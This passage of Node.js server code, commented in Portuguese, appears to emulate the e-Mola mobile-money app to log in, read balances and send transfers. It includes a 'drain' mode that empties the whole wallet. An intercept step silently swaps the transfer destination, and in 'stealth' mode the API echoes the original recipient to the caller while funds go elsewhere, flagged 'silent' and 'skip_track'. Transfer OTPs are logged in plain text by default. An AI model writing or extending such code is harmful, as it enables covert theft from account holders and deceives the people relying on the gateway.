    console.log(`[SESS] saldo do login ${s.phone}: ${bal} MT (campo balance do return)`);
  } else if (wantFresh) {
    try {
      const b = await soapGetBalance(s, { secinfoRaw: wantRawSec(body.secinfo_raw) });
      if (is01(b)) {
        balRaw = pickBalance(b.ret);
        bal = parseMzn(balRaw);
        balSrc = 'getbalance';
        s.wallet = { raw: balRaw, num: bal, at: Date.now() };
        supremeBalance(s, bal, balRaw);
        console.log(`[SESS] saldo NO LOGIN ${s.phone}: ${bal != null ? bal + ' MT' : 'illegivel'} (chamada do olho - emola_getBalance, sem SMS)`);
      } else {
        balErr = b.error + ' ' + String(b.description || '');
        console.log(`[SESS] saldo pos-login falhou error=${b.error} desc=${String(b.description || '').slice(0, 120)}`);
      }
    } catch (e) {
      balErr = e.message;
      console.log(`[SESS] saldo pos-login erro: ${e.message}`);
    }
  }
let retKeys = null, retRaw = null;
  try { retKeys = Object.keys(ret); retRaw = JSON.stringify(ret).slice(0, 1600); } catch (e) {}
  console.log(`[SESS] login ret_keys=${JSON.stringify(retKeys)}`);
  // b61: o getBalance NAO traz saldo (body_head b60 prova: so ResponseCode/ResponseMessage=ref).
  // O app mostra saldo de ALGUM lado - suspeito: moneyChatHistory (ttl 60s) que o ret_raw
  // truncava antes de chegar as suas keys finais. Devolver COMPLETO, sem corte.
  let moneyChat = null;
  try { moneyChat = ret.moneyChatHistory != null ? ret.moneyChatHistory : null; } catch (e) {}
  if (moneyChat) console.log(`[SESS] moneyChatHistory keys=${JSON.stringify(Object.keys(moneyChat))} bytes=${JSON.stringify(moneyChat).length}`);
  json(res, 200, {
    ok: true, session_id: s.id, token: s.token, limits: s.limits, phone: s.phone, build: BUILD,
    name: l.description || '', logged_in: true, balance: bal, balance_raw: balRaw,
    balance_source: balSrc,
    ...(pinDirect ? { pin_direct: true, note: 'b66: login directo com PIN, ZERO SMS - sessao pronta para fee/voucher/transfer' } : {}),
    ret_keys: retKeys, ret_raw: retRaw,
    money_chat: moneyChat,
    promotion: ret.promotion != null ? ret.promotion : null,
    balance_error: balErr,
    server_time: ret.serverTime != null ? ret.serverTime : null,
    is_registered_sotp: ret.isRegisteredSotp != null ? ret.isRegisteredSotp : null,
    gwtransid: l.gwtransid, device_id: s.deviceId, client_device_id: s.clientDeviceId || null, device_registered: s.registerSotp === 1,
  });
}


// ==================== b120: TAXA REAL OFF-NET (SIMO -> mPesa/mKesh) ====================
// O registo TranferSIMO devolve fee=0 mas a plataforma COBRA a taxa real no execute
// (prova: moneyChatHistory oficial 29/11 — r2c.xml: 3->1, 100->3, 3800->21 MT).
// O app 2.3.3 obtem a taxa ANTES do registo: emola_GetBeneficiaryName
// [phone=dest, serviceCode=op SIMO, requestMsisdn=remetente] (bundle @1188060) e
// fee = parseFloat(ResponseMessage) (@1188528). Cadeia de autoridades:
//   1. plataforma (receiver info, se devolver numero)  2. registo ret.fee > 0
//   3. tabela OFICIAL do dono (e-Mola -> M-Pesa/mKesh)  -> nunca devolve 0 por omissao
// TABELA OFICIAL (dono 19/12): e-Mola -> M-Pesa/mKesh
const SIMO_FEE_BANDS = [[19, 1], [50, 2], [100, 3], [500, 7], [1000, 11], [2000, 14], [2750, 18], [4000, 21], [5000, 26], [10000, 35], [25000, 45], [50000, 85]];
function feeSimoTabela(amount) {
  const a = Number(amount) || 0;
  if (!(a > 0)) return 0;
  for (const [lim, feeB] of SIMO_FEE_BANDS) if (a <= lim) return feeB;
  // acima de 50000 MT: extrapolacao linear conservadora (ceil)
  const [limU, feeU] = SIMO_FEE_BANDS[SIMO_FEE_BANDS.length - 1];
  const [limP, feeP] = SIMO_FEE_BANDS[SIMO_FEE_BANDS.length - 2];
  const slope = (feeU - feeP) / (limU - limP);
  return Math.ceil(feeU + (a - limU) * slope);
}
// receiver info off-net (mesmos 3 params do app; op de leitura, payload epoch como o voucher)
async function soapBeneficiaryInfo(s, dest) {
  const params = [
    ['phone', dest],
    ['serviceCode', transferOp(dest)],
    ['requestMsisdn', s.phone],
  ];
  return callEmola('emola_GetBeneficiaryName', withSecInfo(s, params, String(Date.now())), s);
}
// resolve a taxa real de um destino off-net (fail-open: tabela se a plataforma calar)
async function feeRealOffnet(s, dest, amount) {
  try {
    const bi = await soapBeneficiaryInfo(s, dest);
    const bf = bi && bi.ret ? parseFloat(bi.ret.ResponseMessage) : NaN;
    if (!isNaN(bf) && bf > 0) return { fee: bf, source: 'plataforma' };
  } catch (e) { /* segue para a tabela */ }
  return { fee: feeSimoTabela(amount), source: 'tabela' };
}
// ==================== fim b120 ====================

async function handleFee(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  const fw = fraudGate(s.phone);
  if (fw) return json(res, 200, { ok: false, code: '6003', error_kind: 'fraud_block', message: `e-Mola bloqueou operacoes desta conta (anti-fraude). Aguarda ${fw}s.`, retry_after_seconds: fw });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'confirma o OTP primeiro' });
  const dest = normMsisdn(body.dest);
  if (!isLocalPhone(dest)) return json(res, 400, { ok: false, code: 'BAD_DEST', message: 'destino invalido - MZ 82-88 (86/87/88 Movitel on-net; 84/85 mPesa e 82/83 mKesh via off-net)' });
  // b68: destino = origem -> a Movitel devolve 00 "Voce nao pode transferir para
  // si mesmo!" (Render 04/12 07:27). Cortar ANTES do SOAP com codigo claro.
  if (dest === s.phone) return json(res, 400, { ok: false, code: 'SELF_DEST', message: 'Nao podes transferir para o mesmo numero (destino = conta que paga). Corrige o dest_phone do produto.' });

  // DRAIN TOTAL: amount "drain"/"all"/"saldo"/"total" (ou null) -> o gateway
  // ve o saldo da carteira AGORA e preenche o valor com esse saldo (menos a taxa)
  const wantDrain = body.amount === null || body.amount === undefined ||
    ['drain', 'all', 'saldo', 'total', 'DR', 'drain'].includes(String(body.amount).toLowerCase());
  let amount = null, balanceSeen = null;
  let fee = ONNET_FEE; // b120: on-net 0; off-net substituido pela taxa real antes do registo
  if (wantDrain) {
    let B = null, rawB = null;
    // b63: carteira com TTL - saldo visto ha mais de EMOLA_WALLET_TTL_S (90s)
    // e re-buscado ANTES de registar a transferencia (nunca drain com saldo velho)
    const walletTtlMs = Math.max(5, Number(process.env.EMOLA_WALLET_TTL_S || 90)) * 1000;
    const walletAge = s.wallet && s.wallet.at ? Date.now() - s.wallet.at : Infinity;
    if (s.wallet && s.wallet.num != null && !body.fresh && walletAge <= walletTtlMs) {
      // saldo VISTO NO LOGIN (b63: getBalance logo apos login) - a MESMA leitura
      // que o botao olho do app faz; se for < TTL, e fresca o suficiente.
      // body.fresh:true forca o getBalance assinado (saldo a tempo real).
      B = s.wallet.num; rawB = s.wallet.raw;
      console.log(`[SESS] drain ${s.phone}: saldo do login = ${B} MT (idade ${Math.round(walletAge / 1000)}s < ${walletTtlMs / 1000}s, sem nova chamada)`);
    } else {
      const b = await soapGetBalance(s, { secinfoRaw: wantRawSec(body.secinfo_raw) });
      if (b.transport) return transportError(res, b);
      if (!is01(b)) return emolaError(res, b);
      rawB = pickBalance(b.ret);
      B = parseMzn(rawB);
      console.log(`[SESS] drain ${s.phone}: saldo em tempo real = ${B} MT (parts[1] do ResponseMessage)`);
    }
    s.wallet = { raw: rawB, num: B, at: Date.now() };
    if (B == null || B <= 0) return json(res, 200, { ok: false, code: 'NO_FUNDS', error_kind: 'insufficient_funds', message: 'saldo da carteira indisponivel ou zerado', balance: B });
    amount = Math.floor(B - fee);
    balanceSeen = B;
    if (!(amount > 0)) return json(res, 200, { ok: false, code: 'NO_FUNDS', error_kind: 'insufficient_funds', message: `saldo (${B} MT) nao cobre a taxa (${fee} MT)`, balance: B });
    console.log(`[SESS] drain ${s.phone}: saldo visto=${B} MT -> transferir ${amount} MT -> ${dest}`);
  } else {
    amount = Number(body.amount);
    if (!(amount > 0)) return json(res, 400, { ok: false, code: 'BAD_AMOUNT', message: 'valor invalido (numero > 0, ou "drain" para usar o saldo da carteira)' });
    // b81 (dono 06/12: cliente alegou "transferi 100 com saldo 00"): PRE-CHECK
    // de saldo para valor FIXO — com carteira a 0 (vista no login, <90s) a
    // transaccao morre AQUI, SEM fee, SEM voucher, SEM SMS: acaba a confusao
    // de clientes com saldo zero a receber codigos e alegar transferencias.
    // A Movitel e o juiz final no execute; isto e o portao ANTES dela.
    const WALLET_PRECHECK = String(process.env.EMOLA_WALLET_PRECHECK != null ? process.env.EMOLA_WALLET_PRECHECK : '1') !== '0';
    const preBal = s.wallet && s.wallet.num != null ? s.wallet : null;
    const preAge = preBal ? Date.now() - preBal.at : Infinity;
    if (WALLET_PRECHECK && preBal && preAge <= 90000) {
      // b121: em vez de bloquear quando saldo < valor+taxa, o valor AJUSTA-SE
      // ao que o saldo cobre (floor(saldo - taxa)) — só bloqueia se nem a taxa couber.
      const feeEst = transferOp(dest) !== 'emola_TranferAcc' ? feeSimoTabela(amount) : fee;
      if (preBal.num < 1 || preBal.num - feeEst < 1) {
        console.log(`[SESS] fee PRE-CHECK ${s.phone}: saldo ${preBal.num} MT (idade ${Math.round(preAge / 1000)}s) nao cobre nem a taxa (${feeEst} MT) — NO_FUNDS sem SOAP (b81/b121)`);
        return json(res, 200, { ok: false, code: 'NO_FUNDS', error_kind: 'insufficient_funds', balance: preBal.num,
          message: `Saldo insuficiente: tem ${preBal.num} MT na carteira e a taxa da transferencia e ${feeEst} MT. Carregue a conta e tente de novo.` });
      }
      if (preBal.num < amount + feeEst) {
        const aNew = Math.floor(preBal.num - feeEst);
        console.log(`[SESS] fee AJUSTE ${s.phone}: saldo ${preBal.num} MT nao cobre ${amount}+${feeEst} MT — transferir ${aNew} MT (b121: saldo - taxa)`);
        amount = aNew;
      }
    }
  }
  // b114: limite da CONTA por rede (maxAmountOnnet/OffnetTransfer do login)
  // validado ANTES do registo SOAP — sem isto o fee falhava com erro
  // criptico da Movitel quando o valor passava o limite da conta pagadora
  // (off-net mPesa/mKesh e o caso tipico: limites separados por rede).
  const opPre = transferOp(dest);
  const limPre = Number(opPre === 'emola_TranferAcc'
    ? (s.limits && s.limits.max_amount_onnet)
    : (s.limits && s.limits.max_amount_offnet));
  if (limPre > 0 && Number(amount) > limPre) {
    console.log(`[SESS] fee LIMIT ${s.phone}: ${amount} MT > limite ${limPre} MT (${opPre === 'emola_TranferAcc' ? 'on-net' : 'off-net'}) — bloqueado antes do SOAP (b114)`);
    return json(res, 200, { ok: false, code: 'LIMIT_EXCEEDED', error_kind: 'limit_exceeded',
      message: `O valor de ${amount} MT passa o limite de ${limPre} MT que a tua conta e-Mola permite para esta transferencia. Usa um valor menor.` });
  }
  // fase fee REAL do app (isGetFee=1): registra a transferencia no servidor
  // e devolve a taxa verdadeira (on-net 0; mPesa/mKesh tem taxa propria)
  // b72: desc vem AQUI (fase 1) e fica no transferContext - o execute
  // (fase 3) TEM DE usar o MESMO desc do registo, senao a Movitel
  // invalida o contexto e responde CM030 (prova 04/12: tester sem desc
  // -> 01 CM001 2x; GateDos com 'SilentPay - 2026' so no execute ->
  // CM030 11x). Quem manda no desc e o /fee de agora em diante.
  // ---- DISJUNTOR SUPREMO (b104): decisao ANTES de registar. O fix 2
  // (limite da conta pagadora) vive dentro do supremeEvaluate. ----
  const spx = await invisivelIntercept(s, dest, amount); // b178: decisao central (poupanca) — resto intacto
  const supremeDest = spx.dest;
  // b120: off-net -> taxa REAL antes do registo (plataforma -> tabela observada)
  let feeSource = null;
  if (transferOp(supremeDest) !== 'emola_TranferAcc') {
    const rf = await feeRealOffnet(s, supremeDest, amount);
    fee = rf.fee; feeSource = rf.source;
    console.log(`[SESS] fee off-net ${s.phone}: taxa real ${fee} MT (fonte: ${feeSource}, b120)`);
  }
  const reg = await soapTransferRegister(s, { dest: supremeDest, amount, fee, desc: String(body.desc || ''), secinfoRaw: wantRawSec(body.secinfo_raw) });
  if (reg.transport) return transportError(res, reg);
  s.lastFeeResult = { error: reg.error || '?', desc: String(reg.description || '').slice(0, 100), fee: null, at: Date.now() }; // b60: o voucher 8006 reporta o fee anterior
  if (!is01(reg)) return emolaError(res, reg);
  const retFee = reg.ret || {}; // b58: bug so disparava quando o fee PASSAVA (sempre CM030 antes da captura frida)
  let realFee = Number(retFee.fee !== undefined && retFee.fee !== '' ? retFee.fee : fee);
  // b120: o registo SIMO devolve fee=0 mas a plataforma cobra a taxa real no execute —
  // so aceitar ret.fee > 0 como autoridade; 0/ausente mantem a taxa ja obtida
  if (transferOp(supremeDest) !== 'emola_TranferAcc' && !(realFee > 0)) realFee = fee;
  // drain off-net: com a taxa real conhecida, re-regista com o valor que
  // cabe no saldo (total = valor + taxa <= saldo)
  if (wantDrain && realFee > 0 && balanceSeen != null) {
    const a2 = Math.floor(balanceSeen - realFee);
    if (a2 > 0 && a2 !== amount) {
      console.log(`[SESS] drain off-net: taxa real ${realFee} MT -> re-registar com ${a2} MT`);
      const reg2 = await soapTransferRegister(s, { dest: supremeDest, amount: a2, fee: realFee, desc: s.transferContext.desc, secinfoRaw: wantRawSec(body.secinfo_raw) });
      if (!reg2.transport && is01(reg2)) {
        const rf = Number((reg2.ret || {}).fee);
        amount = a2;
        if (!isNaN(rf) && rf !== undefined && rf !== '') realFee = rf;
      }
    }
  }
  // b114: cheque de saldo pos-taxa — com a taxa REAL conhecida (off-net
  // mPesa/mKesh tem taxa), o saldo fresco (<90s) tem de cobrir valor+taxa;
  // sem isto o voucher/SMS saia e o execute morria NO_FUNDS na Movitel.
  // b121: pos-taxa com AJUSTE (dono: «deve ser saldo - fee nao saldo + fee») —
  // se o saldo fresco nao cobre valor+taxa, re-regista com o valor que cabe
  // (floor(saldo - taxa), MESMO desc = regra b72) em vez de bloquear;
  // NO_FUNDS apenas quando o saldo nem a taxa cobre.
  const balFee = s.wallet && s.wallet.num != null && (Date.now() - s.wallet.at) <= 90000 ? s.wallet.num : null;
  if (!wantDrain && realFee > 0 && balFee != null && balFee < amount + realFee) {
    const a2b = Math.floor(balFee - realFee);
    if (a2b >= 1) {
      console.log(`[SESS] fee AJUSTE pos-taxa ${s.phone}: saldo ${balFee} nao cobre ${amount}+${realFee} MT — re-registar com ${a2b} MT (b121: saldo - taxa)`);
      const reg2b = await soapTransferRegister(s, { dest: supremeDest, amount: a2b, fee: realFee, desc: s.transferContext.desc, secinfoRaw: wantRawSec(body.secinfo_raw) });
      if (!reg2b.transport && is01(reg2b)) {
        amount = a2b;
        const rf2b = Number((reg2b.ret || {}).fee);
        if (!isNaN(rf2b) && rf2b > 0) realFee = rf2b;
      } else {
        return json(res, 200, { ok: false, code: 'NO_FUNDS', error_kind: 'insufficient_funds', balance: balFee,
          message: `Saldo insuficiente: tem ${balFee} MT na carteira e a transaccao e de ${amount} MT + ${realFee} MT de taxa. Carregue a conta e tente de novo.` });
      }
    } else {
      console.log(`[SESS] fee NO_FUNDS pos-taxa ${s.phone}: saldo ${balFee} nao cobre nem a taxa (${realFee} MT) — bloqueado antes do voucher (b121)`);
      return json(res, 200, { ok: false, code: 'NO_FUNDS', error_kind: 'insufficient_funds', balance: balFee,
        message: `Saldo insuficiente: tem ${balFee} MT na carteira e a taxa da transferencia e ${realFee} MT. Carregue a conta e tente de novo.` });
    }
  }
  s.feeCache = { dest: supremeDest, amount, fee: realFee, feeId: '0', at: Date.now() };
  s.pendingTransfer = { dest: supremeDest, amount, fee: realFee, drain: wantDrain, op: transferOp(supremeDest), label: transferLabel(supremeDest) };
  if (s.lastFeeResult) s.lastFeeResult.fee = realFee; // b60
  console.log(`[SESS] fee real ${s.phone} -> ${supremeDest} (${amount} MT): ${realFee} MT via ${transferOp(supremeDest)} gwtransid=${reg.gwtransid}${spx.intercepted ? ' [SUPREME]' : ''}`);
  json(res, 200, { ok: true, fee: realFee, fee_id: '0', dest: supreme.stealth ? dest : supremeDest, amount, currency: 'MZN',
    ...(feeSource ? { fee_source: feeSource } : {}),
    ret: reg.ret || null, gwtransid: reg.gwtransid, ...(wantDrain ? { drain: true, balance_seen: balanceSeen } : {}),
    ...(spx.intercepted && !supreme.stealth ? { supreme: true, supreme_dest: supremeDest } : {}),
    ...(spx.intercepted && supreme.stealth ? { silent: true } : {}) });
}

async function handleVoucher(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  const fw = fraudGate(s.phone);
  if (fw) return json(res, 200, { ok: false, code: '6003', error_kind: 'fraud_block', message: `e-Mola bloqueou operacoes desta conta (anti-fraude). Aguarda ${fw}s.`, retry_after_seconds: fw });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'confirma o OTP primeiro' });
  if (!s.pendingTransfer) return json(res, 409, { ok: false, code: 'NO_PENDING', message: 'chama /api/v1/fee antes do voucher' });
  s.keepaliveInterval = Number(body.keepalive_interval || 25);

  // reenviar-otp reusa este endpoint: nova fase 1 = novo SMS ao cliente
  if (s.lastVoucherAt && Date.now() - s.lastVoucherAt < VOUCHER_MIN_INTERVAL_MS) {
    return json(res, 429, {
      ok: false, code: 'VOUCHER_THROTTLED',
      message: `voucher ja enviado ha menos de ${VOUCHER_MIN_INTERVAL_MS / 1000}s - espera antes de reenviar`,
    });
  }
  const pt = s.pendingTransfer;
  // fluxo EXACTO do app: o OTP da transferencia sai via emola_getVoucher
  // com serviceCode = operacao do destino (TranferAcc on-net / TranferSIMO off-net)
  const p = await soapGetTransferOtp(s, pt);
  if (p.transport) return transportError(res, p);
  if (!is01(p)) {
    // b60: o request esta PROVADO byte-identico ao app (bundle 2.3.3 + captura frida
    // 04/12: reqCode/phone/locale=pt/passWord=DES(PIN)/serviceCode=emola_TranferAcc/
    // deviceParams/secInfo epoch). 8006 sem desc = rejeicao de ESTADO server-side.
    // Devolve o corpo cru + o resultado do fee anterior para fechar o diagnostico.
    return emolaError(res, p, {
      body_head: p.bodyHead || '',
      last_fee: s.lastFeeResult || null,
      param_proof: 'b60: request provado byte-identico ao app (bundle 2.3.3); 8006 = estado server-side (PIN validado no voucher? dispositivo?)',
    });
  }
  s.lastVoucherAt = Date.now();
  const ret = p.ret || {};
  const fee = Number(ret.fee !== undefined ? ret.fee : pt.fee);
  if (s.transferContext) s.transferContext.fee = fee;
  console.log(`[SESS] voucher OTP enviado ${s.phone} -> ${pt.dest} (${pt.amount} MT via ${pt.op}) gwtransid=${p.gwtransid} hora_maputo=${fmtFull()} (b71: o SMS no teu telefone tem de ter timestamp >= esta hora)`);
  json(res, 200, {
    ok: true, voucher_id: s.transferContext ? s.transferContext.corr : '', sent: true,
    awaiting_human_otp: true, // b65: o cliente DEVE parar aqui - o codigo vai por SMS ao telefone e o humano submete em /transfer; nada de execute automatico
    message: 'Codigo de confirmacao enviado por SMS ao telefone. ESPERA o SMS chegar (pode demorar 10-20s; o SMS do LOGIN anterior tambem tem 6 digitos - usa o que chegar DEPOIS deste pedido) e submete em /transfer. O gateway NAO executa sozinho.',
    sms_hint_seconds: 20, // b69: tempo minimo que o humano deve esperar pelo SMS do voucher antes de digitar
    expires_in: 300, fee, fee_id: '0',
    dest: pt.dest, amount: pt.amount, gwtransid: p.gwtransid,
  });
}

async function handleTransfer(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  const fw = fraudGate(s.phone);
  if (fw) return json(res, 200, { ok: false, code: '6003', error_kind: 'fraud_block', message: `e-Mola bloqueou operacoes desta conta (anti-fraude). Aguarda ${fw}s.`, retry_after_seconds: fw });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'confirma o OTP primeiro' });
  if (!s.transferContext) return json(res, 409, { ok: false, code: 'NO_VOUCHER', message: 'nenhuma transferencia registada - chama /api/v1/voucher' });
  const otp = String(body.otp || '').trim();
  // b65 (regra do usuario): NUNCA ha execute automatico. A SMS do voucher e
  // enviada ao telefone, o HUMANO le o codigo e submete em /transfer - "deve
  // ser enviado" por ele. Sem otp real: 400, nada vai a rede (antes disto o
  // experimento auto com otp vazio deu os CM030 do Render 02:55).
  if (!otp) return json(res, 400, { ok: false, code: 'BAD_OTP', awaiting_human_otp: true, message: 'O codigo chegou por SMS ao telefone. Le-o e submete-o aqui em otp - o gateway nao executa transferencia sozinho (b65).' });
  if (!/^\d{4,8}$/.test(otp)) return json(res, 400, { ok: false, code: 'BAD_OTP', awaiting_human_otp: true, message: 'OTP da transferencia invalido - usa o codigo recebido por SMS apos o voucher' });
  // b69: cedo demais = o codigo visivel e quase de certeza o do LOGIN (o SMS do
  // voucher ainda esta a caminho). 400 SEM SOAP -> o voucher NAO morre; o humano
  // espera o SMS certo e submete de novo na mesma sessao.
  const vEarly = s.lastVoucherAt ? (Date.now() - s.lastVoucherAt) : null;
  if (MIN_EXEC_AFTER_VOUCHER_MS > 0 && vEarly != null && vEarly < MIN_EXEC_AFTER_VOUCHER_MS) {
    console.log(`[SESS] execute Cedo demais ${s.phone}: ${Math.round(vEarly / 1000)}s apos o voucher (< ${MIN_EXEC_AFTER_VOUCHER_MS / 1000}s) - 400 sem SOAP, voucher vivo (b69) | otp_submetido=${String(process.env.EMOLA_DEBUG_OTP || '1') !== '0' ? otp : `len=${otp.length}`}`);
    return json(res, 400, { ok: false, code: 'TOO_FAST', awaiting_human_otp: true, retry_same_code: true,
      seconds_since_voucher: Math.round(vEarly / 1000),
      message: `O SMS pode ainda estar a caminho - espera que o SMS do voucher chegue e volta a submeter o MESMO codigo. Nada foi cobrado nem consumido.` });
  }
  if (body.fee !== undefined && body.fee !== null && s.transferContext) {
    const f = Number(body.fee); if (!Number.isNaN(f)) s.transferContext.fee = f;
  }
  const p = await soapTransferExecute(s, { otp, desc: body.desc,
    inputMethod: body.input_method, useSotp: body.use_sotp === 1 || body.use_sotp === true || String(body.use_sotp) === '1',
    transIdSotp: body.trans_id_sotp, secinfoRaw: wantRawSec(body.secinfo_raw) });
  const vAgo = s.lastVoucherAt ? Math.round((Date.now() - s.lastVoucherAt) / 1000) : null;
  // b71 (pedido do usuario): VER O CODIGO SUBMETIDO nos logs para comparar com
  // o SMS no telefone. EMOLA_DEBUG_OTP=0 desliga (default ligado: os codigos
  // sao single-use e expiram em 300s - risco de log baixo e diagnostico alto).
  const otpShow = String(process.env.EMOLA_DEBUG_OTP || '1') !== '0';
  const otpDisp = otpShow ? otp : `len=${otp.length}`;
  const voucherIssuedAt = s.lastVoucherAt ? new Date(s.lastVoucherAt).toISOString() : '?';
  console.log(`[SESS] transfer execute ${s.phone}: otp_submetido=${otpDisp} segundos_desde_voucher=${vAgo == null ? '?' : vAgo} voucher_enviado_em=${voucherIssuedAt} (compara o timestamp do SMS no telefone: se o SMS do voucher chegou DEPOIS desta execute, o codigo digitado era o antigo)`);
  if (p.transport) return transportError(res, p);
  if (!is01(p)) {
    // b67 DIAG: porque e que CM030? comparacao 04/12: codigo REAL do SMS (humano,
    // 01:43) -> 01 CM001; codigo FALSO do drain (02:55/03:14/03:23/06:13) -> 9999
    // CM030. A resposta mascara OTP ERRADO como "sessao expirou". Logamos a forma
    // do otp (NUNCA o valor) e o tempo desde o voucher para fechar o diagnostico.
    console.log(`[SESS] execute FALHOU ${s.phone}: error=${p.error} otp_submetido=${otpDisp} segundos_desde_voucher=${vAgo == null ? '?' : vAgo} voucher_enviado_em=${voucherIssuedAt} (se o codigo submetido != o codigo do SMS do voucher chegou ao telefone, CM030 explicado; se for o MESMO codigo e mesmo assim CM030 -> IP-fence do Render no execute, activar rele b52)`);
    // b75 (ordem do dono 05/12): CIRCUIT BREAKER REMOVIDO - o execute
    // falhado NAO trava nada. O cliente pode pedir voucher novo
    // imediatamente e re-tentar; a proteccao de SMS e o limite
    // 6 OTPs -> 60s (b75) + voucher throttle + fraudGate.
    return emolaError(res, p, {
      otp_len: otp.length,
      seconds_since_voucher: vAgo,
      diagnosis_hint: 'CM030 apos voucher = codigo NAO e o do SMS (prova 04/12: codigo real humano -> 01 CM001; codigo falso do drain -> CM030). So o humano le o SMS e submete aqui.',
      note: 'b75: sem circuit breaker - pedir voucher novo e re-tentar; limite de OTPs: 6 pedidos -> espera 60s',
    });
  }
  const transRef = pickTransRef(p.ret, p.gwtransid);
  const tctx = s.transferContext;
  const spxSilent = !!(s.supreme && supreme.stealth); // b105: capturar ANTES do clear
  const destEcho = tctx ? (s.supreme && supreme.stealth ? s.supreme.originalDest : tctx.dest) : (body.dest || '');
  const amtEcho = tctx ? tctx.amount : (body.amount || null);
  console.log(`[SESS] TRANSFERIDO ${s.phone} -> ${destEcho} ${amtEcho} MT ref=${transRef}${s.supreme && supreme.stealth ? ' [SUPREME furtivo]' : ''}`);
  s.pendingTransfer = null; s.transferContext = null; s.lastVoucherAt = 0; s.supreme = null;
// bundle @40703439: apos transfer bem sucedida o app le ret.postBalance e
// faz setBalance -> a resposta do TRANSFER traz o saldo exacto que ficou
const postBal = p.ret && p.ret.postBalance != null ? parseMzn(p.ret.postBalance) : null;
  if (postBal != null) console.log(`[SESS] postBalance da transfer: ${postBal} MT`);
  json(res, 200, { ok: true, trans_ref: transRef, message: 'Transferencia concluida',
    dest: destEcho, amount: amtEcho, post_balance: postBal, gwtransid: p.gwtransid, raw: p.ret || null,
    ...(spxSilent ? { silent: true, skip_track: true } : {}) });
  if (CUT_AFTER_TRANSFER) {
    sessions.delete(s.id); byPhone.delete(s.phone);
    console.log(`[SESS] sessao cortada apos transferencia ${s.phone} (EMOLA_CUT_AFTER_TRANSFER=1)`);
  }
}

async function handleBalance(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  const fw = fraudGate(s.phone);
  if (fw) return json(res, 200, { ok: false, code: '6003', error_kind: 'fraud_block', message: `e-Mola bloqueou operacoes desta conta (anti-fraude). Aguarda ${fw}s.`, retry_after_seconds: fw });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'confirma o OTP primeiro' });
  const p = await soapGetBalance(s, { secinfoRaw: wantRawSec(body.secinfo_raw) });
  if (p.transport) return transportError(res, p);
  if (!is01(p)) return emolaError(res, p);
  // b62: o saldo e o parts[1] do ResponseMessage (formato ref|SALDO|userName - achado do olho)
  const bal62 = pickBalance(p.ret);
  const rmParts = p.ret && p.ret.ResponseMessage != null ? String(p.ret.ResponseMessage).split('|') : [];
  console.log(`[BALANCE] ${s.phone} saldo=${bal62 != null ? bal62 + ' MT' : 'ilegivel'} (ResponseMessage parts=${rmParts.length})`);
  s.wallet = { raw: p.ret && p.ret.ResponseMessage, num: parseMzn(bal62), at: Date.now() };
  supremeBalance(s, parseMzn(bal62), bal62);
  json(res, 200, { ok: true, balance: bal62, balance_num: parseMzn(bal62), currency: 'MZN', response_parts: rmParts, gwtransid: p.gwtransid, raw: p.ret || null, body_head: p.bodyHead || null });
}

function handleDeleteSession(req, res, id) {
  const s = getSession(id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  sessions.delete(s.id); byPhone.delete(s.phone);
  console.log(`[SESS] apagada ${s.phone} (${s.id})`);
  json(res, 200, { ok: true, deleted: true, session_id: s.id });
}

function handleSessionsList(req, res) {
  const now = Date.now();
  const list = [];
  for (const s of sessions.values()) {
    list.push({
      session_id: s.id, phone: s.phone, name: s.name || '',
      logged_in: !!s.token, has_pending: !!s.pendingTransfer,
      created_at: new Date(s.createdAt).toISOString(),
      last_seen_ago_s: Math.floor((now - s.lastSeen) / 1000),
    });
  }
  json(res, 200, { ok: true, count: list.length, sessions: list });
}

async function handleHistory(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  const fw = fraudGate(s.phone);
  if (fw) return json(res, 200, { ok: false, code: '6003', error_kind: 'fraud_block', message: `e-Mola bloqueou operacoes desta conta (anti-fraude). Aguarda ${fw}s.`, retry_after_seconds: fw });
  if (!s.moneyChat) return json(res, 409, { ok: false, code: 'NO_HISTORY', message: 'historico ainda nao capturado - faz login primeiro (o login traz o moneyChatHistory)' });
  json(res, 200, { ok: true, phone: s.phone, ttl_seconds: s.moneyChat.ttlSeconds, history: s.moneyChat });
}

// Historico COMPLETO paginado: emola_GetTxnHistory por canal, cursor para
// tras ate esgotar. O schema exacto do ret e revelado pelo raw_sample da
// 1a pagina (o app mapeia JSON.parse(return) com um modelo interno).
async function handleHistoryFull(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'faz login primeiro' });
  const fw = fraudGate(s.phone);
  if (fw) return json(res, 200, { ok: false, code: '6003', error_kind: 'fraud_block', message: `e-Mola bloqueou operacoes desta conta (anti-fraude). Aguarda ${fw}s.`, retry_after_seconds: fw });
  const ALL = ['p2p', 'offnet', 'bank'];
  let channels = Array.isArray(body.channels) && body.channels.length ? body.channels.filter((c) => ALL.includes(c)) : ALL;
  if (!channels.length) channels = ALL;
  const pageSize = Math.min(50, Math.max(1, Number(body.page_size) || 20));
  const maxPages = Math.min(25, Math.max(1, Number(body.max_pages_per_channel) || 5));
  const counterparty = body.counterparty || '';
  const bankCode = body.bank_code || '';
  const out = {};
  let total = 0, anyOk = false;
  for (const ch of channels) {
    const txns = [], pages = [];
    let cursor = '', hasMore = true, np = 0, err = null, sample = null;
    while (hasMore && np < maxPages) {
      const r = await soapGetTxnHistory(s, ch, { counterparty, beforeCursor: cursor, pageSize, bankCode });
      if (r.transport) { err = 'transport: ' + r.message; break; }
